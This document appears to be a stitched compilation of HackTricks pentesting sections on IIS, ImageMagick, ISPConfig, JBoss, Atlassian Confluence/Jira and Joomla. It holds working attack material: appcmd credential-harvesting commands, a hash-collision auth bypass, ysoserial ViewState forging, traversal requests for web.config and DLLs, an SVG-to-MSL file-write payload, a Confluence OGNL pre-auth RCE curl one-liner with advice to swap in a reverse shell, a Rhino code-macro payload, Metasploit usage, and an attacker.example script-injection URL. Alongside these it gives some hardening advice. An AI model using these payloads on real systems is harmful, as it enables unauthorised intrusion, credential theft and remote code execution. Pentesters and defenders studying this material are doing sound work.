- This technique was **HTTPS-only** because plaintext HTTP is more likely to be **coalesced/merged** before the parser sees separate buffers. - The vulnerable path was **HTTP/1.x header parsing**. **HTTP/2** / **HTTP/3** and **HTTP body parsing** did not hit the same logic. - Exploitation required **tens of thousands of tiny header lines** split across TLS records, so very large request-header limits were needed. - For HTTP.sys specifically, check `HKLM\SYSTEM\CurrentControlSet\Services\HTTP\Parameters\MaxRequestBytes`. - Default **`16384`** bytes is typically too small. - A value **`>= 262144`** makes this specific header-count amplification path reachable. - Keeping it **`<= 65535`** was documented as a conservative mitigation for unpatched systems.

> Source: HackTricks

---

## Why this matters

If the target parses **HTTP/1.x headers** and fully consumes each buffer without merging it, an attacker can try to force a near **1:1 mapping between TLS records and internal buffer references** by sending: - **one complete header line per TLS record** - each line terminated with **`CRLF`** - a **single long-lived HTTPS request** This is useful when the backend keeps **per-buffer metadata** during header parsing. In the 2026 HTTP.sys bug, that metadata growth reached an [integer overflow](../../binary-exploitation/integer-overflow-and-underflow.md) condition in the array capacity field, which later caused a **tiny reallocation + oversized `memmove`** kernel pool overflow.

> Source: HackTricks

---

## HTTPAPI 2.0 404 Error

If you see an error like the following one: (1) (2) (2) (3) (3) (2) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (10) (10) (2).png>) This usually means that the server **did not receive the expected domain name** in the `Host` header.\ Inspect the served **TLS certificate** for domain or subdomain names. If it does not identify the site, you may need to **brute-force virtual hosts** until you find the correct one.

```bash
ffuf -u https://TARGET_IP/ -H 'Host: FUZZ.target.com' -w vhosts.txt -fs 0
```

> Source: HackTricks

---

## Harvesting IIS configuration and credentials with ApplicationHost.config / AppCmd

`ApplicationHost.config` is the root IIS configuration file and usually lives at `%windir%\system32\inetsrv\config\applicationHost.config`. Once you get local code execution on the server, enumerate it before dropping more tooling because it often reveals: - hidden site bindings / internal hostnames - applications mapped outside `C:\inetpub\wwwroot` - custom application-pool identities - virtual-directory credentials - globally registered native modules and per-app handlers/modules Passwords stored there are usually **encrypted at rest** when configured through IIS Manager / AppCmd, but the local IIS management path can still return the **decrypted** values. ```cmd :: Site / app / vdir mapping %windir%\system32\inetsrv\appcmd.exe list site /config %windir%\system32\inetsrv\appcmd.exe list app /config %windir%\system32\inetsrv\appcmd.exe list vdir /config :: App-pool identities / credentials %windir%\system32\inetsrv\appcmd.exe list apppool /text:name %windir%\system32\inetsrv\appcmd.exe list apppool "DefaultAppPool" /text:processModel.identityType %windir%\system32\inetsrv\appcmd.exe list apppool "DefaultAppPool" /text:processModel.userName %windir%\system32\inetsrv\appcmd.exe …
```

> Source: HackTricks

---

## IIS Authentication Bypass with cached passwords (CVE-2022-30209) <a href="#id-3-iis-authentication-bypass" id="id-3-iis-authentication-bypass"></a>

[The full report](https://blog.orange.tw/2022/08/lets-dance-in-the-cache-destabilizing-hash-table-on-microsoft-iis.html) explains that the affected code **did not properly validate the submitted password**. An attacker whose **password hash collides with a key already in the cache** could therefore log in as that user.

```python
# script for sanity check > type test.py def HashString(password): j = 0 for c in map(ord, password): j = c + (101*j)&0xffffffff return j assert HashString('test-for-CVE-2022-30209-auth-bypass') == HashString('ZeeiJT') # before the successful login > curl -I -su 'orange:ZeeiJT' 'http://<iis>/protected/' | findstr HTTP HTTP/1.1 401 Unauthorized # after the successful login > curl -I -su 'orange:ZeeiJT' 'http://<iis>/protected/' | findstr HTTP HTTP/1.1 200 OK
```

> Source: HackTricks

---

## IIS-specific files and extensions worth fuzzing

Generic lists usually miss interesting .NET artifacts. Prioritise paths such as:

```
/web.config /web.config.bak /web.config.old /web.config.txt /global.asax /trace.axd /elmah.axd /connectionstrings.config /appsettings.json /appsettings.Development.json /appsettings.Staging.json /appsettings.Production.json /appsettings.Local.json /secrets.json /WS_FTP.LOG /_vti_pvt/service.cnf
```

Useful IIS extensions to add during content discovery: `.asp,.aspx,.ashx,.asmx,.wsdl,.wadl,.config,.xml,.zip,.txt,.dll,.json`

```bash
ffuf -u https://target.com/FUZZ -w iis-wordlist.txt \ -e .asp,.aspx,.ashx,.asmx,.config,.json,.xml,.zip,.bak,.txt \ -mc 200,301,302,403 -fs 0
```

IIS is case-insensitive, so normalise custom lists first:

```bash
tr '[:upper:]' '[:lower:]' | sort -u
```

> Source: HackTricks

---

## IIS fileless backdoors and in-memory .NET loaders (NET-STAR style)

The Phantom Taurus/NET-STAR toolkit shows a mature pattern for fileless IIS persistence and post‑exploitation entirely inside w3wp.exe. The core ideas are broadly reusable for custom tradecraft and for detection/hunting. Key building blocks: - ASPX bootstrapper hosting an embedded payload: a single .aspx page (e.g., OutlookEN.aspx) carries a Base64‑encoded, optionally Gzip‑compressed .NET DLL. Upon a trigger request it decodes, decompresses and reflectively loads it into the current AppDomain and invokes the main entry point (e.g., ServerRun.Run()). - Cookie‑scoped, encrypted C2 with multi‑stage packing: tasks/results are wrapped with Gzip → AES‑ECB/PKCS7 → Base64 and moved via seemingly legitimate cookie‑heavy requests; operators used stable delimiters (e.g., "STAR") for chunking. - Reflective .NET execution: accept arbitrary managed assemblies as Base64, load via Assembly.Load(byte[]) and pass operator args for rapid module swaps without touching disk. - Operating in precompiled ASP.NET sites: add/manage auxiliary shells/backdoors even when the site is precompiled (e.g., dropper adds dynamic pages/handlers or leverages config handlers) – exposed by commands such as …

> Source: HackTricks

---

## IIS upload quirks

If an upload filter only blocks `.asp` / `.aspx`, IIS may still serve attacker-controlled content from other extensions. For general upload methodology see [this page](../../pentesting-web/file-upload/README.md), but the IIS-specific checks are: - HTML-rendered extensions for stored XSS: `.cer`, `.hxt`, `.htm` - XML/XSS-capable extensions: `.dtd`, `.mno`, `.vml`, `.xsl`, `.xht`, `.svg`, `.xml`, `.xsd`, `.xsf`, `.svgz`, `.xslt`, `.wsdl`, `.xhtml` - SSI extensions worth testing for server-side processing: `.stm`, `.shtm`, `.shtml` - Trailing-dot normalisation bypasses: `shell.aspx.`, `shell.aspx..`, `shell.aspx...` A successful `web.config` or executable upload can escalate directly to RCE; otherwise these extensions are still useful for stored XSS and phishing content hosted on the target domain.

> Source: HackTricks

---

## Internal IP address disclosure

When an IIS deployment returns a redirect, try removing the `Host` header and sending HTTP/1.0. A misconfigured response may place an internal IP address in the `Location` header:

```
nc -v domain.com 80 openssl s_client -connect domain.com:443
```

Response disclosing the internal IP:

```
GET / HTTP/1.0 HTTP/1.1 302 Moved Temporarily Cache-Control: no-cache Pragma: no-cache Location: https://192.168.5.237/owa/ Server: Microsoft-IIS/10.0 X-FEServer: NHEXCHANGE2016
```

> Source: HackTricks

---

## MachineKey loot → ViewState and auth-cookie abuse

If a **`web.config` / `machine.config` leak**, backup disclosure, path traversal, or local shell gives you a `<machineKey>`, treat it as **active RCE / impersonation material** and not only as a secret leak. The same `validationKey` / `decryptionKey` pair can usually be reused to: - forge malicious `__VIEWSTATE` payloads - decrypt or forge `.ASPXAUTH` / ASP.NET application cookies - pivot across sibling IIS nodes that reuse the same static keys In 2025, Microsoft documented real intrusions abusing **publicly disclosed ASP.NET machine keys**, and reported identifying **more than 3,000 exposed keys** in public sources. Therefore, if you recover one key pair from a single app, test whether the same keys are reused across the rest of the farm.

```bash
# Try known/public keys first badsecrets --url https://target.example/app/login.aspx # If you already know the real keys, generate a ViewState payload ysoserial.exe -p ViewState -g TextFormattingRunProperties -c "whoami" \ --path="/app/login.aspx" --apppath="/" \ --validationalg="SHA1" --validationkey="<VALIDATION_KEY>" \ --decryptionalg="AES" --decryptionkey="<DECRYPTION_KEY>"
```

For the **legacy vs .NET 4.5+** details, …

> Source: HackTricks

---

## Basic Authentication bypass

**Bypass** a basic authentication (**IIS 7.5**) trying to access: `/admin:$i30:$INDEX_ALLOCATION/admin.php` or `/admin::$INDEX_ALLOCATION/admin.php` You can try to **mix** this **vulnerability** and the last one to find new **folders** and **bypass** the authentication.

> Source: HackTricks

---

## Microsoft IIS tilde character “\~” Vulnerability/Feature – Short File/Folder Name Disclosure

You can try to **enumerate folders and files** inside every discovered folder (even if it's requiring Basic Authentication) using this **technique**.\ The main limitation of this technique if the server is vulnerable is that **it can only find up to the first 6 letters of the name of each file/folder and the first 3 letters of the extension** of the files. You can use [https://github.com/irsdl/IIS-ShortName-Scanner](https://github.com/irsdl/IIS-ShortName-Scanner) to test for this vulnerability:`java -jar iis_shortname_scanner.jar 2 20 http://10.13.38.11/dev/dca66d38fd916317687e1390a420c3fc/db/` .png>) Original research: [https://soroush.secproject.com/downloadable/microsoft_iis_tilde_character_vulnerability_feature.pdf](https://soroush.secproject.com/downloadable/microsoft_iis_tilde_character_vulnerability_feature.pdf) You can also use **metasploit**: `use scanner/http/iis_shortname_scanner` A nice idea to **find the final name** of the discovered files is to **ask LLMs** for options like it's done in the script [https://github.com/Invicti-Security/brainstorm/blob/main/fuzzer_shortname.py](https://github.com/Invicti-Security/brainstorm/blob/main/fuzzer_shortname.py) You can also …

> Source: HackTricks

---

## **Downloading DLLs**

The mention of a custom namespace hints at a DLL named "**WebApplication1**" present in the /bin directory. Following this, a request to download the **WebApplication1.dll** is shown:

```html
GET /download_page?id=..%2f..%2fbin/WebApplication1.dll HTTP/1.1 Host: example-mvc-application.minded
```

This suggests the presence of other essential DLLs, like **System.Web.Mvc.dll** and **System.Web.Optimization.dll**, in the /bin directory. In a scenario where a DLL imports a namespace called **WebApplication1.Areas.Minded**, an attacker might infer the existence of other web.config files in predictable paths, such as **/area-name/Views/**, containing specific configurations and references to other DLLs in the /bin folder. For example, a request to **/Minded/Views/web.config** can reveal configurations and namespaces that indicate the presence of another DLL, **WebApplication1.AdditionalFeatures.dll**.

> Source: HackTricks

---

## **Exploring Binary Files**

An example of accessing the **web.config** file is shown below:

```html
GET /download_page?id=..%2f..%2fweb.config HTTP/1.1 Host: example-mvc-application.minded
```

This request reveals various settings and dependencies, such as: - **EntityFramework** version - **AppSettings** for webpages, client validation, and JavaScript - **System.web** configurations for authentication and runtime - **System.webServer** modules settings - **Runtime** assembly bindings for numerous libraries like **Microsoft.Owin**, **Newtonsoft.Json**, and **System.Web.Mvc** These settings indicate that certain files, such as **/bin/WebGrease.dll**, are located within the application's /bin folder.

> Source: HackTricks

---

## **Namespaces and Web.Config**

MVC applications also define additional **web.config files** for specific namespaces to avoid repetitive declarations in each file, as demonstrated with a request to download another **web.config**:

```html
GET /download_page?id=..%2f..%2fViews/web.config HTTP/1.1 Host: example-mvc-application.minded
```

> Source: HackTricks

---

## **Root Directory Files**

Files found in the root directory, like **/global.asax** and **/connectionstrings.config** (which contains sensitive passwords), are essential for the application's configuration and operation.

> Source: HackTricks

---

## Common files

From [here](https://www.absolomb.com/2018-01-26-Windows-Privilege-Escalation-Guide/) ``` C:\Apache\conf\httpd.conf C:\Apache\logs\access.log C:\Apache\logs\error.log C:\Apache2\conf\httpd.conf C:\Apache2\logs\access.log C:\Apache2\logs\error.log C:\Apache22\conf\httpd.conf C:\Apache22\logs\access.log C:\Apache22\logs\error.log C:\Apache24\conf\httpd.conf C:\Apache24\logs\access.log C:\Apache24\logs\error.log C:\Documents and Settings\Administrator\NTUser.dat C:\php\php.ini C:\php4\php.ini C:\php5\php.ini C:\php7\php.ini C:\Program Files (x86)\Apache Group\Apache\conf\httpd.conf C:\Program Files (x86)\Apache Group\Apache\logs\access.log C:\Program Files (x86)\Apache Group\Apache\logs\error.log C:\Program Files (x86)\Apache Group\Apache2\conf\httpd.conf C:\Program Files (x86)\Apache Group\Apache2\logs\access.log C:\Program Files (x86)\Apache Group\Apache2\logs\error.log c:\Program Files (x86)\php\php.ini" C:\Program Files\Apache Group\Apache\conf\httpd.conf C:\Program Files\Apache Group\Apache\conf\logs\access.log C:\Program Files\Apache Group\Apache\conf\logs\error.log C:\Program Files\Apache Group\Apache2\conf\httpd.conf C:\Program Files\Apache Group\Apache2\conf\logs\access.log …
```

> Source: HackTricks

---

## Cookieless session path confusion → `/bin` DLL disclosure

Legacy ASP.NET cookieless sessions accept path segments like `(S(X))`. IIS strips those segments during normalisation, which can sometimes expose DLLs from `/bin` even when direct access is denied:

```http
GET /(S(X))/b/(S(X))in/Newtonsoft.Json.dll GET /(S(X))/b/(S(X))in/WebApplication1.dll GET /(S(X))/b/(S(X))in/App_Code.dll
```

After downloading an application DLL, decompile it with dnSpy / dotPeek to recover controllers, routes, hardcoded credentials, API keys, and custom auth logic. Combine this with leaked `web.config` / `Views/web.config` files and the ASP.NET [ViewState exploitation notes](../../pentesting-web/deserialization/exploiting-__viewstate-knowing-the-secret.md) if you recover `<machineKey>` values.

> Source: HackTricks

---

## Leaking source code

Check the full writeup in: [https://blog.mindedsecurity.com/2018/10/from-path-traversal-to-source-code-in.html](https://blog.mindedsecurity.com/2018/10/from-path-traversal-to-source-code-in.html) > [!TIP] > In summary, an application may contain several `web.config` files with references to **assembly identities** and **namespaces**. This information can reveal where binaries are located so you can download them.\ > Decompiling downloaded DLLs can expose additional namespaces. Probe the corresponding directories for more `web.config` files, namespaces, and assembly identities.\ > Also, the files **connectionstrings.config** and **global.asax** may contain interesting information. In **.Net MVC applications**, the **web.config** file plays a crucial role by specifying each binary file the application relies on through **"assemblyIdentity"** XML tags.

> Source: HackTricks

---

## Reverse proxy / IIS path normalisation confusion

If IIS is behind a reverse proxy or WAF, test whether the proxy and IIS canonicalise the path differently:

```
/anything/..%2fadmin/
```

A front proxy may evaluate the request as `/anything/`, while IIS decodes `%2f` into `/`, resolves `..`, and serves `/admin/`. This is especially useful against path-based ACLs, admin panels, and internal-only routes.

> Source: HackTricks

---

## Telerik UI WebResource.axd unsafe reflection (CVE-2025-3600)

Many ASP.NET apps embed Telerik UI for ASP.NET AJAX and expose the unauthenticated handler Telerik.Web.UI.WebResource.axd. When the Image Editor cache endpoint is reachable (type=iec), the parameters dkey=1 and prtype enable unsafe reflection that executes any public parameterless constructor pre‑auth. This yields a universal DoS primitive and can escalate to pre‑auth RCE on apps with insecure AppDomain.AssemblyResolve handlers. See detailed techniques and PoCs here:

> Source: HackTricks

---

## ImageMagick Security

Check further details in [**https://blog.doyensec.com/2023/01/10/imagemagick-security-policy-evaluator.html**](https://blog.doyensec.com/2023/01/10/imagemagick-security-policy-evaluator.html) ImageMagick is commonly used behind upload, thumbnailing, document-conversion, and CI/CD pipelines. That makes it a high-value target whenever untrusted images, SVGs, EPS, PS, or PDFs reach `magick` / `convert`. Classic **ImageTragick**-style payloads are only part of the story. A modern chain can start from a **single SVG** and end in **arbitrary file write** by abusing how ImageMagick generates MVG plus how it delegates EPS/PS parsing to Ghostscript.

> Source: HackTricks

---

## A Starter, Restrictive Policy

A restrictive policy template has been proposed, focusing on stringent resource limitations and access controls. This template serves as a baseline for developing tailored policies that align with specific application requirements. The effectiveness of a security policy can be confirmed using the `identify -list policy` command in ImageMagick. Additionally, the [evaluator tool](https://imagemagick-secevaluator.doyensec.com/) mentioned earlier can be used to refine the policy based on individual needs. For **untrusted uploads**, prefer an **allowlist**. If SVG / EPS / PS are not required, explicitly block the dangerous coders instead of trying to blacklist individual bad payloads:

```xml
<policy domain="coder" rights="none" pattern="{SVG,EPS,PS,MSL}" />
```

Additional hardening: - Disable the Ghostscript delegate in `delegates.xml` if EPS / PS support is not needed. - Keep coder names upper-cased because policy patterns are **case sensitive**. - Prefer a dedicated SVG rasterizer such as `librsvg` for untrusted SVG instead of full ImageMagick + Ghostscript. - Run conversions in a sandbox (`nsjail`, `firejail`, container, read-only filesystem, restricted tmpdir).

> Source: HackTricks

---

## Allowlist vs Denylist Approach

Historically, ImageMagick policies relied on a denylist approach, where specific coders were denied access. However, changes in ImageMagick 6.9.7-7 shifted this paradigm, enabling an allowlist approach. This approach first denies all coders and then selectively grants access to trusted ones, enhancing the security posture.

```xml
... <policy domain="coder" rights="none" pattern="*" /> <policy domain="coder" rights="read | write" pattern="{GIF,JPEG,PNG,WEBP}" /> ...
```

> Source: HackTricks

---

## Case Sensitivity in Policies

It's crucial to note that policy patterns in ImageMagick are case sensitive. As such, ensuring that coders and modules are correctly upper-cased in policies is vital to prevent unintended permissions.

> Source: HackTricks

---

## Ghostscript delegate as the file dropper

ImageMagick usually sends **EPS/PS/PDF** work to a **Ghostscript delegate**. That matters even for an SVG upload, because injected MVG can load an embedded:

```text
data:image/x-eps;base64,...
```

payload. In the published **ImagePanick** repro, Ghostscript `10.06.0` running under SAFER can be abused as a file dropper: - `.tempfile` creates a writable temp file and also extends the read/write/control permit lists for that temp path. - `writestring` stores attacker-controlled MSL bytes. - `renamefile` moves the random temp name to a predictable filename such as `/tmp/payload.msl`. Then a second injected MVG line loads:

```text
msl:/tmp/payload.msl
```

and ImageMagick executes the MSL, producing **arbitrary file write**. From there, writing into a web root, cron path, shell init file, or `authorized_keys` is usually enough for practical RCE or persistence. For more Ghostscript-centric notes, see [Ghostscript Injection](../../pentesting-web/formula-csv-doc-latex-ghostscript-injection.md).

> Source: HackTricks

---

## Policy Fragmentation

Policies may be fragmented across different ImageMagick installations, leading to potential conflicts or overrides. It's recommended to locate and verify the active policy files using commands like:

```shell
$ find / -iname policy.xml
```

> Source: HackTricks

---

## Quick triage

If a target processes untrusted images, first check which dangerous coders and delegates are still available:

```bash
magick -list policy identify -list format | grep -E 'SVG|MSL|PS|EPS|PDF' convert -list delegate | grep -iE 'gs|ghostscript' find / -iname policy.xml 2>/dev/null
```

If the application accepts SVG and the backend simply does:

```bash
magick input.svg output.png
```

that alone may be enough to trigger the chain when weak policies and a Ghostscript delegate are present.

> Source: HackTricks

---

## Resource Limits

ImageMagick is prone to denial of service attacks if not properly configured. Setting explicit resource limits in the policy is essential to prevent such vulnerabilities.

> Source: HackTricks

---

## SVG -> MVG injection -> `msl:` execution

When ImageMagick rasterizes SVG, it first emits an intermediate **MVG** script. If attacker-controlled SVG data reaches that generated MVG without normalizing both LF and CR, an XML-encoded carriage return (`&#13;`) can become a **new MVG line**. A practical injection point is the `<polyline points="...">` attribute because the points string is copied into MVG almost verbatim. A payload like:

```xml
<polyline points="0,0 50,50&#13;image Over 0,0 1,1 'msl:/tmp/payload.msl'&#13;100,0"/>
```

can turn one SVG attribute into attacker-controlled MVG commands. The most useful primitive is:

```text
image Over X,Y W,H 'URL'
```

This does **not** only load remote HTTP resources. It can also trigger internal coders / protocol handlers such as `data:` and `msl:`. If `msl:` is reachable, an attacker can execute **Magick Scripting Language** from disk and turn the bug into **arbitrary file write**:

```xml
<image> <read filename="xc:red[10x10]"/> <write filename="png:/var/www/html/poc.png"/> </image>
```

This is different from older ImageTragick payloads: instead of directly trying to get shell metacharacters into a delegate command, the chain abuses **MVG line injection** and then pivots into a …

> Source: HackTricks

---

## Towards Safer Policies

To address these challenges, a [tool has been developed](https://imagemagick-secevaluator.doyensec.com/) to aid in designing and auditing ImageMagick's security policies. This tool is rooted in extensive research and aims to ensure policies are not only robust but also free from loopholes that could be exploited.

> Source: HackTricks

---

## Language editor PHP code injection (CVE-2023-46818)

- Affected: ISPConfig up to 3.2.11 (fixed in 3.2.11p1) - Preconditions: - Login as the built-in superadmin account `admin` (other roles are not affected according to the vendor) - Language editor must be enabled: `admin_allow_langedit=yes` in `/usr/local/ispconfig/security/security_settings.ini` - Impact: Authenticated admin can inject arbitrary PHP that is written into a language file and executed by the application, achieving RCE in the web context References: NVD entry CVE-2023-46818 and vendor advisory link in the References section below.

> Source: HackTricks

---

## regression (ISPConfig 3.3.0 / 3.3.0p1)

The language editor bug resurfaced in 3.3.0/3.3.0p1 and was fixed in **3.3.0p2**. Preconditions are unchanged (`admin_allow_langedit` and admin login). The same patch also addressed a monitor XSS and world-readable rotated logs. **Notes:** - On 3.3.0/3.3.0p1, world-readable rotated logs under `/usr/local/ispconfig/interface/log/` may leak credentials if debug logging was enabled:

```bash
find /usr/local/ispconfig/interface/log -type f -perm -004 -name '*.gz' -exec zcat {} + | head
```

- Exploit steps match CVE-2023-46818; 3.3.0p2 adds extra checks before language editing.

> Source: HackTricks

---

## Hardening

- Upgrade to **3.2.11p1** or later for the original issue, and to **3.3.0p2** or later for the 2025 regression. - Disable the language editor unless strictly needed:

```
admin_allow_langedit=no
```

- Avoid running the panel as root; configure PHP-FPM or the web server to drop privileges - Enforce strong authentication for the built-in `admin` account

> Source: HackTricks

---

## Metasploit module (released July 2025)

Rapid7 added `exploit/linux/http/ispconfig_lang_edit_php_code_injection`. It checks `admin_allow_langedit` and attempts to enable it when disabled, which requires administrator credentials with system-configuration access.

```text
use exploit/linux/http/ispconfig_lang_edit_php_code_injection set RHOSTS 10.10.10.50 set RPORT 8080 set USERNAME admin set PASSWORD <admin_pass> set TARGETURI / run
```

The module writes a base64-encoded payload through `records[]` and executes it, giving a PHP Meterpreter or custom payload.

> Source: HackTricks

---

## ISPConfig — Overview

ISPConfig is an open-source hosting control panel. Older 3.2.x builds shipped a language file editor feature that, when enabled for the super administrator, allowed arbitrary PHP code injection via a malformed translation record. This can yield RCE in the web server context and, depending on how PHP is executed, privilege escalation. Common paths in the documented installation and lab setup include: - Web root often at `/var/www/ispconfig` when served with `php -S` or via Apache/nginx. - Admin UI reachable on the HTTP(S) vhost (sometimes bound to localhost only; use SSH port-forward if needed). Tip: If the panel is bound locally (e.g. `127.0.0.1:8080`), forward it:

```bash
ssh -L 9001:127.0.0.1:8080 user@target # then browse http://127.0.0.1:9001
```

> Source: HackTricks

---

## Enumeration and Exploitation Techniques

Check for exposed legacy and current management endpoints, including `/admin-console/`, `/jmx-console/`, `/management/`, `/web-console/`, `/web-console/ServerInfo.jsp`, and `/status?full=true`. The available paths vary by JBoss generation and configuration. Legacy JBoss deployments may expose an HTML JMX console or invoker servlets; Red Hat's security guidance recommends restricting these administrative access points. - Test authentication rather than assuming a default password. If a management interface is exposed, enumerate its version, enabled roles, and accessible operations before attempting any authenticated checks. - On legacy installations, also check `/web-console/Invoker`, `/invoker/JMXInvokerServlet`, `/restricted/JMXInvokerServlet`, and `/invoker/EJBInvokerServlet`. These invokers can transport serialized invocations to MBeans or EJB/JNDI services, so an exposed or weakly protected endpoint may provide powerful management operations. The **clusterd** toolkit and Metasploit's `auxiliary/scanner/http/jboss_vulnscan` module automate checks for exposed JBoss interfaces and known deployment weaknesses.

> Source: HackTricks

---

## Exploitation Resources

**JexBoss** can identify and validate several known JBoss and Java deserialization issues. Use active exploitation only with explicit authorization and verify the detected product/version before selecting a check.

> Source: HackTricks

---

## Finding Vulnerable Targets

Search engines may reveal inadvertently indexed management endpoints. For assets within the authorized scope, one possible query is `inurl:status EJBInvokerServlet`.

> Source: HackTricks

---

## Atlassian Plugins

As indicated in this [**blog**](https://cyllective.com/blog/posts/atlassian-audit-plugins), in the documentation about [Plugin modules ↗](https://developer.atlassian.com/server/framework/atlassian-sdk/plugin-modules/) it's possible to check the different types of plugins, like: - [REST Plugin Module ↗](https://developer.atlassian.com/server/framework/atlassian-sdk/rest-plugin-module): Expose RESTful API endpoints - [Servlet Plugin Module ↗](https://developer.atlassian.com/server/framework/atlassian-sdk/servlet-plugin-module/): Deploy Java servlets as part of a plugin - [Macro Plugin Module ↗](https://developer.atlassian.com/server/confluence/macro-module/): Implement Confluence Macros, i.e. parameterised HTML templates This is an example of the macro plugin type: Macro plugin example ```java package com.atlassian.tutorial.macro; import com.atlassian.confluence.content.render.xhtml.ConversionContext; import com.atlassian.confluence.macro.Macro; import com.atlassian.confluence.macro.MacroExecutionException; import java.util.Map; public class helloworld implements Macro { public String execute(Map<String, String> map, String body, ConversionContext conversionContext) throws …
```

> Source: HackTricks

---

## Backdoor Plugin

[**This post**](https://cyllective.com/blog/posts/atlassian-malicious-plugin) describes different (malicious) actions that could perform a malicious Jira plugin. You can find [**code example in this repo**](https://github.com/cyllective/malfluence). These are some of the actions a malicious plugin could perform: - **Hiding Plugins from Admins**: A malicious plugin can inject front-end JavaScript that hides the plugin from administrators. - **Exfiltrating Attachments and Pages**: A plugin can access and exfiltrate Confluence data available to its execution context. - **Stealing Session Tokens**: A plugin can add an endpoint that echoes request headers and JavaScript that sends session data to it. - **Command Execution**: A malicious server-side plugin can execute operating-system commands. - **Reverse Shell**: Or get a reverse shell. - **DOM Proxying**: If the confluence is inside a private network, it would be possible to establish a connection through the browser of some user with access to it and for example contact the server command executing through it.

> Source: HackTricks

---

## Check Privileges

In Jira, **privileges can be checked** by any user, authenticated or not, through the endpoints `/rest/api/2/mypermissions` or `/rest/api/3/mypermissions`. These endpoints reveal the user's current privileges. A notable concern arises when **non-authenticated users hold privileges**, indicating a **security vulnerability** that could potentially be eligible for a **bounty**. Similarly, **unexpected privileges for authenticated users** also highlight a **vulnerability**. An important **update** was made on **1st February 2019**, requiring the 'mypermissions' endpoint to include a **'permission' parameter**. This requirement aims to **enhance security** by specifying the privileges being queried: [check it here](https://developer.atlassian.com/cloud/jira/platform/change-notice-get-my-permissions-requires-permissions-query-parameter/#change-notice---get-my-permissions-resource-will-require-a-permissions-query-parameter) - ADD_COMMENTS - ADMINISTER - ADMINISTER_PROJECTS - ASSIGNABLE_USER - ASSIGN_ISSUES - BROWSE_PROJECTS - BULK_CHANGE - CLOSE_ISSUES - CREATE_ATTACHMENTS - CREATE_ISSUES - CREATE_PROJECT - CREATE_SHARED_OBJECTS - DELETE_ALL_ATTACHMENTS - DELETE_ALL_COMMENTS - …

> Source: HackTricks

---

## CVE-2023-22527 – unauthenticated template/OGNL injection (10.0)

* Affects Confluence Data Center/Server 8.0.x–8.5.3 & 8.4.5. Vulnerable Velocity template `text-inline.vm` allows OGNL evaluation without authentication. * Quick PoC (command runs as confluence user):

```bash
curl -k -X POST "https://confluence.target.com/template/aui/text-inline.vm" \ -H 'Content-Type: application/x-www-form-urlencoded' \ --data 'label=aaa%27%2b#request.get("KEY_velocity.struts2.context").internalGet("ognl").findValue(#parameters.poc[0],{})%2b%27&poc=@org.apache.struts2.ServletActionContext@getResponse().setHeader("x-cmd",(new+freemarker.template.utility.Execute()).exec({"id"}))'
```

* Response header `x-cmd` will contain the command output. Swap `id` for a reverse shell payload. * Scanner: nuclei template `http/cves/2023/CVE-2023-22527.yaml` (ships in nuclei-templates ≥9.7.5).

> Source: HackTricks

---

## CVE-2024-21683 – authenticated RCE via Code Macro upload

* A Confluence administrator can upload a crafted language definition through **Configure Code Macro**; affected versions pass tainted content to the Rhino script engine, leading to RCE. * For a shell, upload a `.lang` file containing payload like:

```xml
<?xml version="1.0"?> <languages> <language key="pwn" name="pwn" namespace="java.lang"> <tokens> <token scope="normal">${"".getClass().forName("java.lang.Runtime").getRuntime().exec("id")}</token> </tokens> </language> </languages>
```

* Trigger by selecting the malicious language in any Code Macro body. Metasploit module `exploit/multi/http/atlassian_confluence_rce_cve_2024_21683` automates auth + upload + exec.

> Source: HackTricks

---

## API Unauthenticated Information Disclosure:

Joomla 4.0.0 through 4.2.7 is affected by CVE-2023-23752, an improper API access check that can disclose configuration data. Exposure depends on the deployed configuration and accessible API routes; upgrade rather than relying on route filtering. - Users: `http://<host>/api/v1/users?public=true` - Config File: `http://<host>/api/index.php/v1/config/application?public=true` **MSF module:** `scanner/http/joomla_api_improper_access_checks`; Exploit-DB also preserves a Ruby proof of concept.

> Source: HackTricks

---

## Brute-Force

The `joomla-bruteforce` script can perform bounded credential testing against the login.

```shell-session
sudo python3 joomla-brute.py -u http://joomla-site.local/ -w /usr/share/metasploit-framework/data/wordlists/http_default_pass.txt -usr admin admin:admin
```

> Source: HackTricks

---

## Discovery/Footprinting

- Check the **meta**

```bash
curl https://www.joomla.org/ | grep Joomla | grep generator <meta name="generator" content="Joomla! - Open Source Content Management" />
```

- robots.txt

```
# If the Joomla site is installed within a folder # eg www.example.com/joomla/ then the robots.txt file # MUST be moved to the site root # eg www.example.com/robots.txt # AND the joomla folder name MUST be prefixed to all of the # paths. [...]
```

- README.txt

```
1- What is this? * This is a Joomla! installation/upgrade package to version 3.x * Joomla! Official site: https://www.joomla.org * Joomla! 3.9 version history - [https://docs.joomla.org/Special:MyLanguage/Joomla_3.9_version_history](https://docs.joomla.org/Special:MyLanguage/Joomla_3.9_version_history) * Detailed changes in the Changelog: https://github.com/joomla/joomla-cms/commits/staging
```

> Source: HackTricks

---

## Version

- In **/administrator/manifests/files/joomla.xml** you can see the version. - In **/language/en-GB/en-GB.xml** you can get the version of Joomla. - In **plugins/system/cache/cache.xml** you can see an approximate version.

> Source: HackTricks

---

## From XSS to RCE

- **JoomSploit** documents chains that elevate XSS into RCE or other critical impact on supported Joomla 3.x through 5.x targets. It supports: - _**Privilege escalation:**_ Creates a user in Joomla. - _**(RCE) Built-in template edit:**_ Edits a built-in Joomla template. - _**(Custom) Custom Exploits:**_ Custom Exploits for Third-Party Joomla Plugins.

> Source: HackTricks

---

## Joomla Statistics

Joomla publishes opt-in anonymous usage statistics, including CMS, PHP, database, and operating-system distributions. The values below are only a historical response example; query the API for current data.

```bash
curl -s https://developer.joomla.org/stats/cms_version | python3 -m json.tool { "data": { "cms_version": { "3.0": 0, "3.1": 0, "3.10": 6.33, "3.2": 0.01, "3.3": 0.02, "3.4": 0.05, "3.5": 12.24, "3.6": 22.85, "3.7": 7.99, "3.8": 17.72, "3.9": 27.24, "4.0": 3.21, "4.1": 1.53, "4.2": 0.82, "4.3": 0, "5.0": 0 }, "total": 2951032 } }
```

> Source: HackTricks

---

## `getContextPath()` Link Manipulation

Some JSP applications prepend `request.getContextPath()` to relative resource URLs in attributes such as `src`, `href`, or `action`. If a servlet container incorporates attacker-controlled path parameters into that value and the template does not apply HTML-attribute encoding, HTML character references can transform the rendered value into a protocol-relative URL on an attacker-controlled host.

```text
http://127.0.0.1:8080/&sol;attacker.example/xss.js&num;/..;/..;/contextPathExample/test.jsp
```

